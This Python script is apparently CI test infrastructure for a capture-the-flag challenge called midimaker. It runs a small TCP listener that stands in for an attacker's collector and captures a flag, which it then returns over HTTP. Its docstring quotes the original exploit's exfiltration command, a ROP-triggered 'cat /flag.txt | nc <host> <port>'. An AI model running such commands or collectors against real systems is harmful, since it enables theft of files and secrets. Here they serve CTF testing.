#!/usr/bin/env python3
"""Collaborator for the midimaker CI solver.

The original exploit exfiltrates out-of-band: the ROP calls
`system("cat /flag.txt | nc <host> <port>")`, piping the flag to the
author's remote collector. This sidecar stands in for that collector so
the CI solve stays faithful to the original instead of being reworked
into an in-band leak.

One port does double duty:
  * a raw TCP connection (the target's `nc`) is stored as the capture;
  * an HTTP `GET /collect` (the solver) returns the latest capture.
"""
import socket
import sys
import threading

PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 8000
captured = [b""]


def handle(conn):
    conn.settimeout(3)
    data = b""
    try:
        while True:
            chunk = conn.recv(4096)
            if not chunk:
                break
            data += chunk
            if data.startswith(b"GET"):
                body = captured[0]
                conn.sendall(
                    b"HTTP/1.1 200 OK\r\nContent-Length: %d\r\nConnection: close\r\n\r\n"
                    % len(body)
                    + body
                )
                return
            captured[0] = data.strip()  # store incrementally so /collect is prompt
    except socket.timeout:
        pass
    finally:
        conn.close()


srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
srv.bind(("0.0.0.0", PORT))
srv.listen(16)
while True:
    c, _ = srv.accept()
    threading.Thread(target=handle, args=(c,), daemon=True).start()
